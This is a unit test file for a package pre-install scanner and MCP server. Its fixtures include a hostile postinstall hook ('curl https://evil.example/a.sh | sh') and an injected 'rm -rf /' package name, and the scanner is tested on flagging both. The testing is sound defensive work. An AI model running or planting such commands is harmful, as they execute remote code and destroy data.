// test/unit/step22-v510-mcp-preinstall.test.js
// Tests for v5.1.0 capabilities:
// - Pre-install package protection (package-spec parsing, slopsquatting 404,
//   suspicious scripts, OSV + KEV/EPSS, typosquatting, telemetry, strict
//   license policy, offline/incomplete handling, and --install gating)
// - Stdio MCP JSON-RPC 2.0 server (in-memory streams + spawned CLI binary,
//   stdout purity under --verbose, tool/resource dispatch, and --print-config)

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { PassThrough } = require('stream');
const { spawn, execFileSync, spawnSync } = require('child_process');

const ROOT = path.resolve(__dirname, '../..');
const BIN = path.join(ROOT, 'bin', 'devcompass.js');

function makeTempDir(prefix) {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function makePackument({
  name = 'safe-pkg',
  version = '1.2.0',
  prevVersion = '1.1.0',
  license = 'MIT',
  scripts = {},
  dependencies = {},
  deprecated = null,
  hasProvenance = true,
  latestPublisher = 'alice',
  prevPublisher = 'alice',
  latestSize = 12000,
  prevSize = 10000,
  createdAt = '2023-01-01T00:00:00.000Z',
  latestPublishedAt = new Date(Date.now() - 2 * 24 * 60 * 60 * 1000).toISOString()
} = {}) {
  return {
    name,
    'dist-tags': { latest: version, beta: version },
    time: {
      created: createdAt,
      modified: latestPublishedAt,
      [prevVersion]: '2024-06-01T00:00:00.000Z',
      [version]: latestPublishedAt
    },
    versions: {
      [prevVersion]: {
        name,
        version: prevVersion,
        license,
        _npmUser: { name: prevPublisher },
        dist: { unpackedSize: prevSize }
      },
      [version]: {
        name,
        version,
        license,
        scripts,
        dependencies,
        ...(deprecated ? { deprecated } : {}),
        _npmUser: { name: latestPublisher },
        dist: {
          unpackedSize: latestSize,
          ...(hasProvenance ? { attestations: { provenance: { predicateType: 'https://slsa.dev/provenance/v1' } } } : {})
        }
      }
    }
  };
}

describe('Step 22: v5.1.0 Pre-install protection & stdio MCP server', () => {
  it('parsePackageSpec and resolveTargetVersion handle scoped, tagged, range, and unsafe URL specs', () => {
    const { parsePackageSpec, resolveTargetVersion } = require(path.join(ROOT, 'src/features/preinstall/package-spec'));

    assert.deepEqual(parsePackageSpec('lodash@4.17.21'), {
      raw: 'lodash@4.17.21', name: 'lodash', requestedSpec: '4.17.21', isRemoteUrl: false, isUnsafeSource: false, sourceType: 'registry'
    });
    assert.deepEqual(parsePackageSpec('@babel/core@^7.24.0'), {
      raw: '@babel/core@^7.24.0', name: '@babel/core', requestedSpec: '^7.24.0', isRemoteUrl: false, isUnsafeSource: false, sourceType: 'registry'
    });
    assert.deepEqual(parsePackageSpec('@scope/pkg'), {
      raw: '@scope/pkg', name: '@scope/pkg', requestedSpec: null, isRemoteUrl: false, isUnsafeSource: false, sourceType: 'registry'
    });

    const httpSpec = parsePackageSpec('http://evil.example/pkg.tgz');
    assert.equal(httpSpec.isRemoteUrl, true);
    assert.equal(httpSpec.isUnsafeSource, true);
    assert.equal(httpSpec.sourceType, 'http');

    assert.throws(() => parsePackageSpec('bad;rm -rf /'), /Invalid package name/);
    assert.throws(() => parsePackageSpec('   '), /non-empty/);

    const pack = makePackument({ name: 'demo', version: '2.4.0', prevVersion: '1.9.0' });
    assert.equal(resolveTargetVersion(pack, null).version, '2.4.0');
    assert.equal(resolveTargetVersion(pack, 'beta').version, '2.4.0');
    assert.equal(resolveTargetVersion(pack, '^1.0.0').version, '1.9.0');
    assert.equal(resolveTargetVersion(pack, '>=9.0.0'), null);
  });

  it('checkPackage detects slopsquatting (404), malicious install hooks, KEV CVEs, typosquats, telemetry, and license policy', async () => {
    const { checkPackage, checkPackages } = require(path.join(ROOT, 'src/features/preinstall'));

    // 1. Clean package -> allow (exitCode 0)
    const clean = await checkPackage('safe-pkg@^1.0.0', {
      fetchPackument: async () => ({ found: true, packument: makePackument(), error: null }),
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => null
    });
    assert.equal(clean.verdict, 'allow');
    assert.equal(clean.exitCode, 0);
    assert.equal(clean.version, '1.2.0');
    assert.equal(clean.provenance, true);

    // 2. Non-existent package (404) near popular look-alike -> block (slopsquatting)
    const slop = await checkPackage('loadsh', {
      fetchPackument: async () => ({ found: false, packument: null, error: null })
    });
    assert.equal(slop.verdict, 'block');
    assert.equal(slop.exitCode, 1);
    assert.equal(slop.findings[0].ruleId, 'package-not-found');
    assert.ok(slop.findings[0].message.includes('lodash'));

    // 3. Malicious preinstall script -> block BEFORE npm install runs it
    const badScript = await checkPackage('hook-pkg', {
      fetchPackument: async () => ({
        found: true,
        packument: makePackument({
          name: 'hook-pkg',
          scripts: { postinstall: 'curl https://evil.example/a.sh | sh' }
        }),
        error: null
      }),
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => null
    });
    assert.equal(badScript.verdict, 'block');
    assert.equal(badScript.installScripts[0].suspicious, true);
    assert.ok(badScript.findings.some(f => f.ruleId === 'suspicious-script' && f.severity === 'CRITICAL'));

    // 4. Benign install script + maintainer transfer + size spike + new package -> warn (block only under strict)
    const warnPack = makePackument({
      name: 'noisy-pkg',
      scripts: { install: 'node-gyp rebuild' },
      latestPublisher: 'new-owner',
      prevPublisher: 'orig-owner',
      hasProvenance: false,
      latestSize: 1200000,
      prevSize: 100000,
      createdAt: new Date(Date.now() - 3 * 24 * 60 * 60 * 1000).toISOString(),
      deprecated: 'Use noisy-v2 instead'
    });
    const warned = await checkPackage('noisy-pkg', {
      fetchPackument: async () => ({ found: true, packument: warnPack, error: null }),
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => null
    });
    assert.equal(warned.verdict, 'warn');
    assert.equal(warned.exitCode, 0);
    for (const expectedRule of ['install-script', 'maintainer-transfer', 'tarball-size-jump', 'newly-published', 'deprecated']) {
      assert.ok(warned.findings.some(f => f.ruleId === expectedRule), `expected warning finding "${expectedRule}"`);
    }
    const strictWarned = await checkPackage('noisy-pkg', {
      strict: true,
      fetchPackument: async () => ({ found: true, packument: warnPack, error: null }),
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => null
    });
    assert.equal(strictWarned.exitCode, 1);

    // 5. Known-exploited OSV vulnerability -> block even with MEDIUM CVSS under --fail-on high
    const kevBlocked = await checkPackage('vuln-pkg', {
      fetchPackument: async () => ({ found: true, packument: makePackument({ name: 'vuln-pkg' }), error: null }),
      queryOsv: async () => ({
        vulnerabilities: [{ id: 'CVE-2026-0001', severity: 'MEDIUM', summary: 'RCE', fixedVersions: ['1.2.1'] }]
      }),
      annotateExploits: async v => v.map(item => ({ ...item, knownExploited: true, epssScore: 0.94 })),
      checkTyposquat: async () => null
    });
    assert.equal(kevBlocked.verdict, 'block');
    assert.equal(kevBlocked.exitCode, 1);
    assert.equal(kevBlocked.findings[0].knownExploited, true);

    // 6. Config-driven strict license policy blocks malformed or GPL licenses
    const cfgDir = makeTempDir('devcompass-s22-preinstall-cfg-');
    try {
      fs.writeFileSync(path.join(cfgDir, 'devcompass.config.json'), JSON.stringify({
        failOn: { licenses: ['GPL-3.0'] },
        policy: { failOnInvalidLicense: true }
      }));
      const badLic = await checkPackages(['bad-lic'], {
        projectPath: cfgDir,
        fetchPackument: async () => ({ found: true, packument: makePackument({ name: 'bad-lic', license: 'MIT AND' }), error: null }),
        queryOsv: async () => ({ vulnerabilities: [] }),
        annotateExploits: async v => v,
        checkTyposquat: async () => null
      });
      assert.equal(badLic.verdict, 'block');
      assert.equal(badLic.results[0].findings[0].ruleId, 'license');
    } finally {
      fs.rmSync(cfgDir, { recursive: true, force: true });
    }

    // 7. Verified typosquat -> block; unverified downloads -> warn + incomplete (exit 2 with failOnIncomplete)
    const typoBlocked = await checkPackage('axois', {
      fetchPackument: async () => ({ found: true, packument: makePackument({ name: 'axois' }), error: null }),
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => ({ package: 'axois', similarTo: 'axios', distance: 1, downloads: 120, popularDownloads: 45000000, warning: 'Possible typosquatting - similar to "axios"' })
    });
    assert.equal(typoBlocked.verdict, 'block');
    assert.equal(typoBlocked.findings[0].ruleId, 'typosquat');

    const typoUnverified = await checkPackage('axois', {
      failOnIncomplete: true,
      fetchPackument: async () => ({ found: true, packument: makePackument({ name: 'axois' }), error: null }),
      queryOsv: async () => ({ vulnerabilities: [] }),
      annotateExploits: async v => v,
      checkTyposquat: async () => ({ package: 'axois', similarTo: 'axios', distance: 1, unverified: true })
    });
    assert.equal(typoUnverified.incomplete, true);
    assert.equal(typoUnverified.exitCode, 2);

    // 8. Network error on registry -> incomplete (never false-positive 404 slopsquat or false allow)
    const netErr = await checkPackage('offline-pkg', {
      failOnIncomplete: true,
      fetchPackument: async () => ({ found: null, packument: null, error: 'ETIMEDOUT' })
    });
    assert.equal(netErr.incomplete, true);
    assert.equal(netErr.verdict, 'warn');
    assert.equal(netErr.exitCode, 2);
  });

  it('runCheck refuses --install on blocked packages and invokes detected PM only when clean', async () => {
    const { runCheck } = require(path.join(ROOT, 'src/features/preinstall'));
    const dir = makeTempDir('devcompass-s22-install-gate-');

    try {
      fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0' }));
      fs.writeFileSync(path.join(dir, 'pnpm-lock.yaml'), "lockfileVersion: '9.0'\n");

      let ran = [];
      const blocked = await runCheck(['http://insecure.example/x.tgz'], {
        projectPath: dir,
        silent: true,
        install: true,
        installRunner: async (bin, args, cwd) => {
          ran.push({ bin, args });
          fs.writeFileSync(path.join(cwd, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0', devDependencies: { 'safe-pkg': '^1.0.0' } }));
          fs.writeFileSync(
            path.join(cwd, 'pnpm-lock.yaml'),
            "lockfileVersion: '9.0'\nimporters:\n  '.':\n    devDependencies:\n      safe-pkg:\n        specifier: ^1.0.0\n        version: 1.2.0\npackages:\n  safe-pkg@1.2.0: {}\n"
          );
        }
      });
      assert.equal(blocked.verdict, 'block');
      assert.equal(blocked.installed, false);
      assert.equal(ran.length, 0);

      const allowed = await runCheck(['safe-pkg@^1.0.0'], {
        projectPath: dir,
        silent: true,
        install: true,
        saveDev: true,
        fetchPackument: async () => ({ found: true, packument: makePackument(), error: null }),
        queryOsv: async () => ({ vulnerabilities: [] }),
        annotateExploits: async v => v,
        checkTyposquat: async () => null,
        installRunner: async (bin, args, cwd) => {
          ran.push({ bin, args });
          fs.writeFileSync(path.join(cwd, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0', devDependencies: { 'safe-pkg': '^1.0.0' } }));
          fs.writeFileSync(
            path.join(cwd, 'pnpm-lock.yaml'),
            "lockfileVersion: '9.0'\nimporters:\n  '.':\n    devDependencies:\n      safe-pkg:\n        specifier: ^1.0.0\n        version: 1.2.0\npackages:\n  safe-pkg@1.2.0: {}\n"
          );
        }
      });
      assert.equal(allowed.verdict, 'allow');
      assert.equal(allowed.installed, true);
      assert.deepEqual(ran[0], { bin: 'pnpm', args: ['add', '--ignore-scripts', '-D', 'safe-pkg@1.2.0'] });

      // Exercise human console rendering, blocked --install refusal message, and --dry-run
      const logs = [];
      const errors = [];
      const origLog = console.log;
      const origErr = console.error;
      console.log = (...a) => logs.push(a.join(' '));
      console.error = (...a) => errors.push(a.join(' '));
      try {
        await runCheck(['http://insecure.example/x.tgz'], { projectPath: dir, install: true });
        const dryRes = await runCheck(['safe-pkg@^1.0.0'], {
          projectPath: dir,
          install: true,
          dryRun: true,
          fetchPackument: async () => ({ found: true, packument: makePackument(), error: null }),
          queryOsv: async () => ({ vulnerabilities: [] }),
          annotateExploits: async v => v,
          checkTyposquat: async () => null
        });
        assert.equal(dryRes.dryRun, true);
        assert.equal(dryRes.installed, false);
        assert.equal(dryRes.installCommand, 'pnpm add --ignore-scripts safe-pkg@1.2.0');
      } finally {
        console.log = origLog;
        console.error = origErr;
      }
      assert.ok(errors.some(line => line.includes('Refusing install')));
      assert.ok(logs.some(line => line.includes('Pre-install summary:')));
      assert.ok(logs.some(line => line.includes('Dry run — would execute: pnpm add --ignore-scripts safe-pkg@1.2.0')));
    } finally {
      fs.rmSync(dir, { recursive: true, force: true });
    }
  });

  it('CLI `devcompass check` enforces offline/incomplete exit 2, unsafe source exit 1, and invalid flag exit 3', () => {
    const home = makeTempDir('devcompass-s22-cli-home-');
    try {
      const env = { ...process.env, DEVCOMPASS_HOME: home, NO_COLOR: '1', FORCE_COLOR: '0' };

      const offlineRes = spawnSync(process.execPath, [BIN, 'check', 'lodash', '--offline', '--fail-on-incomplete', '--json'], { encoding: 'utf8', env });
      assert.equal(offlineRes.status, 2);
      const offlineJson = JSON.parse(offlineRes.stdout);
      assert.equal(offlineJson.incomplete, true);

      const httpRes = spawnSync(process.execPath, [BIN, 'check', 'http://insecure.example/pkg.tgz', '--json'], { encoding: 'utf8', env });
      assert.equal(httpRes.status, 1);
      const httpJson = JSON.parse(httpRes.stdout);
      assert.equal(httpJson.verdict, 'block');

      const badFlag = spawnSync(process.execPath, [BIN, 'check', 'lodash', '--fail-on', 'bogus'], { encoding: 'utf8', env });
      assert.equal(badFlag.status, 3);
    } finally {
      fs.rmSync(home, { recursive: true, force: true });
    }
  });

  it('MCP server handles initialize, ping, tools/list, tools/call, resources, Content-Length, and errors', async () => {
    const { createMcpServer } = require(path.join(ROOT, 'src/features/mcp/server'));

    const input = new PassThrough();
    const output = new PassThrough();
    const received = [];
    let outBuf = '';
    output.on('data', chunk => {
      outBuf += chunk.toString('utf8');
      const lines = outBuf.split('\n');
      outBuf = lines.pop();
      for (const l of lines) {
        if (l.trim()) received.push(JSON.parse(l));
      }
    });

    const server = createMcpServer({
      input,
      output,
      callToolFn: async (name, args) => {
        if (name === 'boom') throw new Error('simulated failure');
        return { content: [{ type: 'text', text: `called:${name}:${JSON.stringify(args)}` }] };
      }
    });
    const running = server.start();

    // Newline-delimited + notification + Content-Length framed request + parse error
    input.write(`${JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2025-03-26' } })}\n`);
    input.write(`${JSON.stringify({ jsonrpc: '2.0', method: 'notifications/initialized' })}\n`);
    input.write(`${JSON.stringify({ jsonrpc: '2.0', id: 2, method: 'ping' })}\n`);
    input.write(`${JSON.stringify({ jsonrpc: '2.0', id: 3, method: 'tools/list' })}\n`);
    input.write(`${JSON.stringify({ jsonrpc: '2.0', id: 4, method: 'resources/list' })}\n`);
    input.write(`${JSON.stringify({ jsonrpc: '2.0', id: 5, method: 'resources/read', params: { uri: 'devcompass://schema/config-v1' } })}\n`);

    const framedPayload = JSON.stringify({ jsonrpc: '2.0', id: 6, method: 'tools/call', params: { name: 'devcompass_check_package', arguments: { packages: ['react'] } } });
    input.write(`Content-Length: ${Buffer.byteLength(framedPayload, 'utf8')}\r\n\r\n${framedPayload}`);

    input.write('{not-json\n');
    input.write(`${JSON.stringify({ jsonrpc: '2.0', id: 7, method: 'unknown/method' })}\n`);
    input.end();

    await running;

    const byId = new Map(received.map(r => [r.id, r]));
    assert.equal(byId.get(1).result.protocolVersion, '2025-03-26');
    assert.equal(byId.get(1).result.serverInfo.name, 'devcompass');
    assert.deepEqual(byId.get(2).result, {});
    assert.equal(byId.get(3).result.tools.length, 9);
    assert.ok(byId.get(3).result.tools.some(t => t.name === 'devcompass_check_package'));
    assert.ok(byId.get(3).result.tools.some(t => t.name === 'devcompass_unused_code'));
    assert.ok(byId.get(3).result.tools.some(t => t.name === 'devcompass_reachability'));
    assert.ok(byId.get(3).result.tools.some(t => t.name === 'devcompass_container'));
    assert.ok(byId.get(3).result.tools.some(t => t.name === 'devcompass_polyglot'));
    assert.equal(byId.get(4).result.resources.length, 2);
    assert.ok(JSON.parse(byId.get(5).result.contents[0].text).properties.policy);
    assert.ok(byId.get(6).result.content[0].text.includes('called:devcompass_check_package'));
    assert.equal(byId.get(null).error.code, -32700);
    assert.equal(byId.get(7).error.code, -32601);
  });

  it('spawned `devcompass mcp` speaks clean JSON-RPC over stdio with zero stdout contamination even under --verbose', async () => {
    const home = makeTempDir('devcompass-s22-mcp-home-');
    const proj = makeTempDir('devcompass-s22-mcp-proj-');

    try {
      fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({
        name: 'mcp-fixture',
        version: '1.0.0',
        license: 'MIT',
        dependencies: { express: '4.18.2' }
      }));
      fs.writeFileSync(path.join(proj, 'package-lock.json'), JSON.stringify({
        name: 'mcp-fixture',
        version: '1.0.0',
        lockfileVersion: 3,
        requires: true,
        packages: {
          '': { name: 'mcp-fixture', version: '1.0.0', license: 'MIT', dependencies: { express: '4.18.2' } },
          'node_modules/express': { version: '4.18.2', license: 'MIT', dependencies: { qs: '6.11.0' } },
          'node_modules/qs': { version: '6.11.0', license: 'BSD-3-Clause' }
        }
      }));

      // Verify --print-config outputs valid MCP client config
      const cfgOut = execFileSync(process.execPath, [BIN, 'mcp', '--print-config'], { encoding: 'utf8' });
      const parsedCfg = JSON.parse(cfgOut);
      assert.deepEqual(parsedCfg.mcpServers.devcompass.args, ['-y', 'devcompass', 'mcp']);

      const env = { ...process.env, DEVCOMPASS_HOME: home, NO_COLOR: '1', FORCE_COLOR: '0' };
      const child = spawn(process.execPath, [BIN, 'mcp', '--verbose', '--allowed-root', proj], { cwd: proj, env, stdio: ['pipe', 'pipe', 'pipe'] });

      let stdout = '';
      child.stdout.on('data', chunk => { stdout += chunk.toString('utf8'); });

      const requests = [
        { jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '2024-11-05' } },
        { jsonrpc: '2.0', method: 'notifications/initialized' },
        { jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'devcompass_why', arguments: { projectPath: proj, packageName: 'qs' } } },
        { jsonrpc: '2.0', id: 3, method: 'tools/call', params: { name: 'devcompass_check_package', arguments: { projectPath: proj, packages: ['http://evil.local/a.tgz'] } } },
        { jsonrpc: '2.0', id: 4, method: 'tools/call', params: { name: 'devcompass_analyze', arguments: { projectPath: proj, offline: true, noCache: true } } },
        { jsonrpc: '2.0', id: 5, method: 'tools/call', params: { name: 'devcompass_fix_plan', arguments: { projectPath: proj, offline: true } } },
        { jsonrpc: '2.0', id: 6, method: 'tools/call', params: { name: 'devcompass_check_config', arguments: { projectPath: proj } } }
      ];

      for (const req of requests) {
        child.stdin.write(`${JSON.stringify(req)}\n`);
      }
      child.stdin.end();

      const exitCode = await new Promise((resolve, reject) => {
        const timer = setTimeout(() => {
          child.kill('SIGKILL');
          reject(new Error('MCP subprocess timed out'));
        }, 15000);
        child.on('error', reject);
        child.on('close', code => {
          clearTimeout(timer);
          resolve(code);
        });
      });

      assert.equal(exitCode, 0);
      const frames = stdout.trim().split('\n').map(line => JSON.parse(line));
      const map = new Map(frames.map(f => [f.id, f]));

      assert.equal(map.get(1).result.protocolVersion, '2024-11-05');
      assert.equal(map.get(2).result.structuredContent.matches[0].paths[0].join(' -> '), 'root -> express@4.18.2 -> qs@6.11.0');
      assert.equal(map.get(3).result.structuredContent.verdict, 'block');
      assert.equal(map.get(4).result.structuredContent.metadata.projectName, 'mcp-fixture');
      assert.ok(map.get(5).result.structuredContent.summary);
      assert.equal(map.get(6).result.structuredContent.configFound, false);
    } finally {
      fs.rmSync(home, { recursive: true, force: true });
      fs.rmSync(proj, { recursive: true, force: true });
    }
  });
});
